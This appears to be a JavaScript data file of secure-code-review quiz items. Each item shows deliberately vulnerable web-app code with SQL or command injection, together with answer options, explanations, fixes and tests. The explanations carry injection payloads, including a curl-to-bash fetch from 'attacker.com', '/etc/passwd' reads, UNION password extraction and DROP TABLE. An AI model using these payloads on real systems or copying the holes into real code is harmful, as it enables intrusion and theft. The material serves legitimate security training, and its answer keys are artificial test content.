const CHALLENGES_D02_SET2 = [
  {
    id: "d02_08",
    day: 2,
    order: 8,
    title: "Product Search Filter",
    language: "python",
    difficulty: 1,
    category: "sql-injection",
    code: `from flask import Flask, request, jsonify
from models import db

app = Flask(__name__)

@app.route('/api/products/search')
def search_products():
    category = request.args.get('category', '')
    min_price = request.args.get('min_price', '0')
    sort_by = request.args.get('sort', 'name')

    query = f"""
        SELECT id, name, price, category
        FROM products
        WHERE category = '{category}'
        AND price >= {min_price}
        ORDER BY {sort_by}
    """
    results = db.engine.execute(query)
    return jsonify([dict(r) for r in results])`,
    vulnerableLine: 12,
    options: [
      { text: "SQL Injection in multiple parameters (category, min_price, sort_by)", correct: true },
      { text: "SQL Injection only in the category parameter", correct: false },
      { text: "Information Disclosure via error messages", correct: false },
      { text: "Missing authentication on product search", correct: false }
    ],
    explanation: "Three separate injection points: category uses string interpolation in quotes (classic injection), min_price is a numeric injection (no quotes needed), and sort_by allows ORDER BY injection. Each has a different exploitation technique.",
    inputTrace: "request.args → f-string SQL → category in WHERE, min_price in comparison, sort_by in ORDER BY — three user inputs reach the query",
    trap: "You might spot the category injection and stop. But min_price (no quotes, numeric context) and sort_by (ORDER BY injection for data extraction) are equally dangerous and use different techniques.",
    fix: `from sqlalchemy import text

@app.route('/api/products/search')
def search_products():
    category = request.args.get('category', '')
    min_price = request.args.get('min_price', '0')
    sort_by = request.args.get('sort', 'name')

    allowed_sorts = {'name', 'price', 'category'}
    if sort_by not in allowed_sorts:
        sort_by = 'name'

    query = text(f"""
        SELECT id, name, price, category FROM products
        WHERE category = :cat AND price >= :min_p
        ORDER BY {sort_by}
    """)
    results = db.engine.execute(query, cat=category, min_p=float(min_price))
    return jsonify([dict(r) for r in results])`,
    filename: "product_search",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> High — three injection points with different SQL contexts. ORDER BY injection enables boolean-based blind extraction even when UNION isn't possible. <strong>Business impact:</strong> Full database dump: customer data, pricing, internal records.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Test each parameter independently: category with quotes, min_price with OR 1=1, sort_by with CASE-based payloads.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Parameterize all WHERE/HAVING values. For ORDER BY and other identifiers, use an allowlist of valid column names.</div>`,
  },

  {
    id: "d02_09",
    day: 2,
    order: 9,
    title: "Git Repository Viewer",
    language: "ruby",
    difficulty: 2,
    category: "command-injection",
    code: `class RepositoriesController < ApplicationController
  before_action :authenticate_user!

  def show_file
    repo = current_user.repositories.find(params[:repo_id])
    branch = params[:branch] || 'main'
    filepath = params[:path]

    content = \`git -C #{repo.local_path} show #{branch}:#{filepath}\`

    render json: { content: content, path: filepath }
  rescue => e
    render json: { error: 'File not found' }, status: :not_found
  end
end`,
    vulnerableLine: 9,
    options: [
      { text: "Command Injection via backtick execution with user input", correct: true },
      { text: "Path Traversal in the git show command", correct: false },
      { text: "Insecure Direct Object Reference on repo_id", correct: false },
      { text: "Information Disclosure via error handling", correct: false }
    ],
    explanation: "Both branch and filepath are interpolated into a backtick shell command. An attacker can inject shell commands through either parameter: branch=main;whoami or path=file$(cat /etc/passwd). Ruby backticks execute strings as shell commands.",
    inputTrace: "params[:branch], params[:path] → `git ... #{branch}:#{filepath}` → shell execution — two user inputs in a shell command",
    trap: "The repo is properly scoped to current_user, so it looks secure. But the branch and filepath parameters are trusted and injected into a shell command. The backtick syntax is easy to miss as a command execution sink.",
    fix: `require 'open3'

def show_file
  repo = current_user.repositories.find(params[:repo_id])
  branch = params[:branch] || 'main'
  filepath = params[:path]

  # Validate branch name format
  unless branch.match?(/\\A[a-zA-Z0-9\\/_.-]+\\z/)
    return render json: { error: 'Invalid branch' }, status: :bad_request
  end

  stdout, stderr, status = Open3.capture3(
    'git', '-C', repo.local_path, 'show', "#{branch}:#{filepath}"
  )

  if status.success?
    render json: { content: stdout, path: filepath }
  else
    render json: { error: 'File not found' }, status: :not_found
  end
end`,
    filename: "repositories_controller",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Trivial — shell metacharacters in branch or path parameters execute arbitrary commands. <strong>Business impact:</strong> Remote code execution as the web server user, access to all repositories and server credentials.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Send branch=main;id and verify no command output appears in the response.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Never use backticks or system() with user input. Use Open3.capture3 with argument arrays. SAST rules should flag backtick interpolation.</div>`,
  },

  {
    id: "d02_10",
    day: 2,
    order: 10,
    title: "Database Backup Scheduler",
    language: "javascript",
    difficulty: 2,
    category: "command-injection",
    code: `const express = require('express');
const { exec } = require('child_process');
const router = express.Router();

router.post('/api/admin/backup', adminAuth, (req, res) => {
  const { database, format } = req.body;

  const timestamp = new Date().toISOString().replace(/[:.]/g, '-');
  const filename = \`backup_\${database}_\${timestamp}.\${format}\`;

  exec(\`pg_dump -Fc \${database} > /backups/\${filename}\`, (err) => {
    if (err) return res.status(500).json({ error: 'Backup failed' });
    res.json({ message: 'Backup created', filename });
  });
});

module.exports = router;`,
    vulnerableLine: 10,
    options: [
      { text: "Command Injection via database name and format in exec()", correct: true },
      { text: "Path Traversal in the backup filename", correct: false },
      { text: "Denial of Service — no rate limiting on backups", correct: false },
      { text: "No vulnerability — admin-only endpoint", correct: false }
    ],
    explanation: "Both database and format from the request body are interpolated into an exec() shell command. An attacker can inject: database='mydb; curl attacker.com/shell.sh | bash' to execute arbitrary commands on the server.",
    inputTrace: "req.body.database, req.body.format → template literal in exec() → shell execution — user input in a shell command",
    trap: "The endpoint requires admin auth and looks like a standard DevOps utility. But exec() with string interpolation is command injection regardless of who calls it. Admin credentials can be compromised.",
    fix: `const { execFile } = require('child_process');

router.post('/api/admin/backup', adminAuth, (req, res) => {
  const { database, format } = req.body;

  if (!/^[a-zA-Z0-9_]+$/.test(database)) {
    return res.status(400).json({ error: 'Invalid database name' });
  }
  const allowedFormats = ['sql', 'dump', 'tar'];
  if (!allowedFormats.includes(format)) {
    return res.status(400).json({ error: 'Invalid format' });
  }

  const timestamp = new Date().toISOString().replace(/[:.]/g, '-');
  const filename = \`backup_\${database}_\${timestamp}.\${format}\`;

  execFile('pg_dump', ['-Fc', database, '-f', \`/backups/\${filename}\`], (err) => {
    if (err) return res.status(500).json({ error: 'Backup failed' });
    res.json({ message: 'Backup created', filename });
  });
});`,
    filename: "backup_admin",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Trivial — inject shell metacharacters into database or format field. <strong>Business impact:</strong> Full server compromise through RCE, potential data exfiltration of all database backups.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Send database="test; whoami" and verify the response doesn't contain command output.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Replace exec() with execFile() and pass arguments as arrays. Allowlist valid database names. SAST rules should flag exec() with template literals.</div>`,
  },

  {
    id: "d02_11",
    day: 2,
    order: 11,
    title: "User Lookup by Email",
    language: "python",
    difficulty: 1,
    category: "sql-injection",
    code: `from flask import Flask, request, jsonify
import psycopg2

app = Flask(__name__)
conn = psycopg2.connect(database="myapp")

@app.route('/api/users/lookup')
@admin_required
def lookup_user():
    email = request.args.get('email', '')

    cursor = conn.cursor()
    cursor.execute(
        "SELECT id, email, role FROM users WHERE email LIKE '%" + email + "%'"
    )
    rows = cursor.fetchall()
    return jsonify([{"id": r[0], "email": r[1], "role": r[2]} for r in rows])`,
    vulnerableLine: 14,
    options: [
      { text: "SQL Injection via string concatenation in LIKE clause", correct: true },
      { text: "Information Disclosure — returns user roles", correct: false },
      { text: "Denial of Service via wildcard LIKE query", correct: false },
      { text: "No vulnerability — parameterized query", correct: false }
    ],
    explanation: "The email parameter is concatenated directly into the SQL LIKE clause. An attacker can break out of the LIKE string with a quote and inject arbitrary SQL: email=%' UNION SELECT password,2,3 FROM users--",
    inputTrace: "request.args.get('email') → string concatenation → cursor.execute('...LIKE %' + email + '%') — classic string concatenation injection",
    trap: "The LIKE clause with % wildcards makes it look like the developer was doing something intentional with the user input. But concatenation, not parameterization, is the problem. The % is part of the SQL, not a sanitization.",
    fix: `@app.route('/api/users/lookup')
@admin_required
def lookup_user():
    email = request.args.get('email', '')

    cursor = conn.cursor()
    cursor.execute(
        "SELECT id, email, role FROM users WHERE email LIKE %s",
        (f"%{email}%",)
    )
    rows = cursor.fetchall()
    return jsonify([{"id": r[0], "email": r[1], "role": r[2]} for r in rows])`,
    filename: "user_lookup",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> High — UNION-based injection through the LIKE clause can extract any table. <strong>Business impact:</strong> Credential dump, privilege escalation, full database access.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Send email=%' OR '1'='1 and verify it doesn't return all users.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Always use parameterized queries (%s placeholders with psycopg2). SAST rules should flag string concatenation near .execute() calls.</div>`,
  },

  {
    id: "d02_12",
    day: 2,
    order: 12,
    title: "Report Generator",
    language: "ruby",
    difficulty: 2,
    category: "sql-injection",
    code: `class ReportsController < ApplicationController
  before_action :authenticate_user!

  def generate
    table_name = params[:table]
    columns = params[:columns] || '*'
    conditions = params[:where] || '1=1'

    query = "SELECT #{columns} FROM #{table_name} WHERE #{conditions}"
    results = ActiveRecord::Base.connection.execute(query)

    respond_to do |format|
      format.json { render json: results.to_a }
      format.csv { send_data to_csv(results), filename: 'report.csv' }
    end
  end

  private

  def to_csv(results)
    CSV.generate { |csv| results.each { |row| csv << row.values } }
  end
end`,
    vulnerableLine: 8,
    options: [
      { text: "SQL Injection — user controls table, columns, and WHERE clause", correct: true },
      { text: "CSV Injection in the export", correct: false },
      { text: "Missing authorization check", correct: false },
      { text: "Mass Assignment vulnerability", correct: false }
    ],
    explanation: "The user controls the entire query structure: table name, column list, and WHERE clause are all interpolated from params. This is effectively a raw SQL execution endpoint disguised as a report generator. An attacker can query any table in the database.",
    inputTrace: "params[:table], params[:columns], params[:where] → string interpolation → ActiveRecord::Base.connection.execute — user writes the SQL",
    trap: "It looks like a legitimate report builder feature. The 'WHERE 1=1' default suggests the developer understood SQL but failed to realize they were creating an arbitrary SQL execution interface.",
    fix: `ALLOWED_TABLES = {
  'orders' => %w[id status total created_at],
  'products' => %w[id name category price],
}.freeze

def generate
  table = ALLOWED_TABLES.key?(params[:table]) ? params[:table] : nil
  return render json: { error: 'Invalid table' }, status: :bad_request unless table

  cols = (params[:columns]&.split(',') || ['*']).select { |c| ALLOWED_TABLES[table].include?(c) || c == '*' }

  results = ActiveRecord::Base.connection.exec_query(
    "SELECT #{cols.join(', ')} FROM #{table} WHERE user_id = $1",
    'Report', [current_user.id]
  )
  render json: results.to_a
end`,
    filename: "reports_controller",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Critical — this is essentially a SQL console exposed as an API. Any table, any column, any condition. <strong>Business impact:</strong> Complete database compromise. Attacker can read credentials, modify data, drop tables.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Send table=users&columns=password&where=1=1 and verify it's rejected.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Never allow users to specify table names, column names, or WHERE clauses. Use allowlists for valid report configurations. This pattern should trigger a critical SAST alert.</div>`,
  },

  {
    id: "d02_13",
    day: 2,
    order: 13,
    title: "DNS Lookup Tool",
    language: "javascript",
    difficulty: 2,
    category: "command-injection",
    code: `const express = require('express');
const { exec } = require('child_process');
const router = express.Router();

router.get('/api/tools/dns', (req, res) => {
  const domain = req.query.domain;
  const recordType = req.query.type || 'A';

  if (!domain) {
    return res.status(400).json({ error: 'Domain required' });
  }

  exec(\`dig +short \${recordType} \${domain}\`, (err, stdout) => {
    if (err) return res.status(500).json({ error: 'Lookup failed' });

    const records = stdout.trim().split('\\n').filter(Boolean);
    res.json({ domain, type: recordType, records });
  });
});

module.exports = router;`,
    vulnerableLine: 12,
    options: [
      { text: "Command Injection via domain and recordType in exec()", correct: true },
      { text: "SSRF — the server resolves attacker-chosen domains", correct: false },
      { text: "Information Disclosure of internal DNS records", correct: false },
      { text: "No vulnerability — dig is a read-only tool", correct: false }
    ],
    explanation: "Both domain and recordType are injected into a shell command via exec(). An attacker can inject commands: domain=example.com;cat /etc/passwd or recordType=A;whoami. The shell interprets semicolons as command separators.",
    inputTrace: "req.query.domain, req.query.type → template literal → exec(`dig ... ${recordType} ${domain}`) → shell command",
    trap: "dig is a read-only DNS tool, so it seems harmless. But the vulnerability isn't in dig — it's in exec() with shell interpretation. The injected command runs alongside dig, not through it.",
    fix: `const { execFile } = require('child_process');

router.get('/api/tools/dns', (req, res) => {
  const domain = req.query.domain;
  const recordType = req.query.type || 'A';

  if (!domain || !/^[a-zA-Z0-9.-]+$/.test(domain)) {
    return res.status(400).json({ error: 'Invalid domain' });
  }
  const validTypes = ['A', 'AAAA', 'MX', 'NS', 'TXT', 'CNAME', 'SOA'];
  if (!validTypes.includes(recordType.toUpperCase())) {
    return res.status(400).json({ error: 'Invalid record type' });
  }

  execFile('dig', ['+short', recordType, domain], (err, stdout) => {
    if (err) return res.status(500).json({ error: 'Lookup failed' });
    const records = stdout.trim().split('\\n').filter(Boolean);
    res.json({ domain, type: recordType, records });
  });
});`,
    filename: "dns_tool",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Trivial — inject shell metacharacters into either query parameter. <strong>Business impact:</strong> RCE on the server. Network reconnaissance tools are common pivot points for lateral movement.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Send domain=example.com;id and type=A;whoami and verify neither executes.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Use execFile() with argument arrays instead of exec(). Validate domain format with regex. For DNS lookups specifically, use the dns module instead of shelling out.</div>`,
  },

  {
    id: "d02_14",
    day: 2,
    order: 14,
    title: "Dynamic Table Join",
    language: "python",
    difficulty: 2,
    category: "sql-injection",
    code: `from flask import Flask, request, jsonify
from models import db

app = Flask(__name__)

@app.route('/api/analytics/query')
@admin_required
def analytics_query():
    """Run a filtered analytics query."""
    metric = request.args.get('metric', 'revenue')
    group_by = request.args.get('group_by', 'month')
    start_date = request.args.get('start', '2024-01-01')
    end_date = request.args.get('end', '2024-12-31')

    query = db.text(f"""
        SELECT {group_by}, SUM({metric}) as total
        FROM analytics
        WHERE date BETWEEN :start AND :end
        GROUP BY {group_by}
        ORDER BY {group_by}
    """)
    result = db.engine.execute(query, start=start_date, end=end_date)
    return jsonify([dict(r) for r in result])`,
    vulnerableLine: 15,
    options: [
      { text: "SQL Injection via metric and group_by — parameterized dates don't protect identifiers", correct: true },
      { text: "No vulnerability — the query uses parameterized dates", correct: false },
      { text: "Information Disclosure of analytics data", correct: false },
      { text: "Denial of Service via expensive GROUP BY", correct: false }
    ],
    explanation: "The dates use proper parameterization (:start, :end), but metric and group_by are interpolated as identifiers using f-strings. SQL parameters only protect values, not identifiers like column and table names. An attacker can inject: metric=1) UNION SELECT password FROM users--",
    inputTrace: "request.args → f-string → {group_by} and {metric} in SELECT/GROUP BY — identifiers can't be parameterized, but they're not validated either",
    trap: "The developer correctly used :start and :end as SQL parameters, which shows security awareness. This makes the f-string interpolation of metric and group_by look intentional and safe. But SQL parameterization doesn't work for identifiers.",
    fix: `VALID_METRICS = {'revenue', 'orders', 'users', 'sessions'}
VALID_GROUPS = {'day', 'week', 'month', 'quarter', 'year'}

@app.route('/api/analytics/query')
@admin_required
def analytics_query():
    metric = request.args.get('metric', 'revenue')
    group_by = request.args.get('group_by', 'month')

    if metric not in VALID_METRICS or group_by not in VALID_GROUPS:
        return jsonify({"error": "invalid parameters"}), 400

    start_date = request.args.get('start', '2024-01-01')
    end_date = request.args.get('end', '2024-12-31')

    query = db.text(f"""
        SELECT {group_by}, SUM({metric}) as total FROM analytics
        WHERE date BETWEEN :start AND :end
        GROUP BY {group_by} ORDER BY {group_by}
    """)
    result = db.engine.execute(query, start=start_date, end=end_date)
    return jsonify([dict(r) for r in result])`,
    filename: "analytics_query",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> High — UNION injection through the identifier positions bypasses the parameterized dates. <strong>Business impact:</strong> Full database access despite partial use of parameterized queries.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Send metric=1) UNION SELECT 1-- and group_by=1; DROP TABLE users-- and verify both are rejected.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Allowlist valid identifiers (column/table names). SQL parameterization only protects values, never identifiers — this is a common misconception.</div>`,
  },
];
